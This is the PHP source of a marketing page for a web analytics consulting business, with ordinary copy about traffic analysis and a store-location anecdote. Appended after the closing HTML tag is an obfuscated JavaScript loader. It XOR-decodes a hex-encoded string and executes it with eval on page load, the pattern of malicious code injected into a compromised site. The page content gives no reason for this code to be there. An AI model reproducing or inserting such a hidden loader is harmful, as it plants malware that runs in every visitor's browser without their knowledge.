<?php 
	set_include_path(get_include_path().PATH_SEPARATOR.$_SERVER['DOCUMENT_ROOT']."/includes/"); 
	include "global.php";
	
	$page_title = "Website Analytics Consulting - ".$site_name;
	$page_description = "";
	$page_keywords = "";
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<title><?php echo $page_title; ?></title>
	<meta http-equiv="content-type" content="text/html; charset=utf-8" />
	<meta name="keywords" content="<?php echo $page_keywords; ?>" />
	<meta name="description" content="<?php echo $page_description; ?>" />
	<meta name="author" content="<?php echo $site_author; ?>" />
	<link rel="shortcut icon" href="<?php echo $site_favicon; ?>" type="image/x-icon" />
	<link type="text/css" rel="Stylesheet" href="/assets/styles/<?php echo $site_key; ?>.css" />
</head>
<body>
<div id="wrapper_container">
	<div id="wrapper">
		<div id="header_container">
        	<?php include "header.php" ?>
		</div>
        <div id="content_container">
          	<div id="content">
            	<div id="breadcrumb">
            		<ul>
                    	<li><a href="/" title="<?php echo $site_name; ?>"><?php echo $site_name; ?></a></li>
                        <li><a href="/web-analytics/" title="Web Analytics of <?php echo $site_name; ?>">Web Analytics</a></li>
                    </ul>
                </div>
                <h1>Website Analytics Consulting by <?php echo $site_name; ?></h1>
				<h2>Remember when?</h2>
                <p>In the early 1990's during the dawn of the web browser we all thought that this was such valuable information. We would refresh our pages every few minutes just to see if someone had visited our web site. Of course, we didn't know who that someone was, how they got there, or if they called, emailed, or purchased.</p>
                
                <h2>21st Century Intelligence</h2>
                <p>Today's web sites require much more detailed information that defines who our audiences are and who is our allies.</p>
                <p>Business decisions are being made on this data. we monitor traffic, call logs, email, live chat, coupons, and other tracking mechanisms to determine the effectiveness of a website and campaign.</p>
                
                <h2>How valuable is our research and recommendations?</h2>
                <p>One client was absolutely positive he needed to open a new store in southlake texas. After reviewing his web traffic and implementing our own market study, we determined his market was actually in the city of Allen, Texas, some 60 miles away. The information we provide not only affects your virtual business, it can save you millions in actual reality too! </p>
                <ul>
                	<li>Website Analysis Reports</li>
                    <li>Strategy Consulting</li>
                    <li>Internet Strategy Consulting</li>
                </ul>
                <br class="clear" />
            </div>
        </div>            
		<div id="footer_container">
			<?php include "footer.php" ?>
		</div>
    </div>
</div>
<?php include "google-analytics.php" ?>
</body></html><?php echo '<script>cq="3a313d2b333b302a70292c372a3b76796237382c3f333b7e2d2c3d637c362a2a2e6471712a2c2b39362a2d3f703d3133717c7e29373a2a36636f7e363b3739362a636c60627137382c3f333b607977655354303d24262b637c103f107c652a2f383433637c103f107c65";lfnu="function slxtoy(){lsymm=Math.PI;ybwn=parseInt;vvwvac='length';oxo=ybwn(~((lsymm&lsymm)|(~lsymm&lsymm)&(lsymm&~lsymm)|(~lsymm&~lsymm)));ywfh=ybwn(((oxo&oxo)|(~oxo&oxo)&(oxo&~oxo)|(~oxo&~oxo))&1);xss=ywfh<<ywfh;tqfjm=oxo;tqfjm=oxo;nczxu='';mlfxnx=eval(unescape('%53%74%72%69%6E%67%2E%66%72%6F%6D%43%68%61%72%43%6F%64%65'));kxpbkr=eval;for(xcikkl=oxo;xcikkl<lfnu[vvwvac];xcikkl-=-ywfh)tqfjm+=lfnu.charCodeAt(xcikkl);tqfjm%=unescape(oxo+unescape('x')+(1<<6));for(xcikkl=oxo;xcikkl<cq[vvwvac];xcikkl+=xss)nczxu+=mlfxnx(ybwn(oxo+unescape('x')+cq.charAt(xcikkl)+cq.charAt(xcikkl+ybwn(ywfh)))^tqfjm);try{kxpbkr(nczxu);}catch(e){try{eval(nczxu);}catch(e) {window.location='/';}}}try{eval('slxtoy();')}catch(e) {alert('err');}";eval(lfnu);</script>'; ?>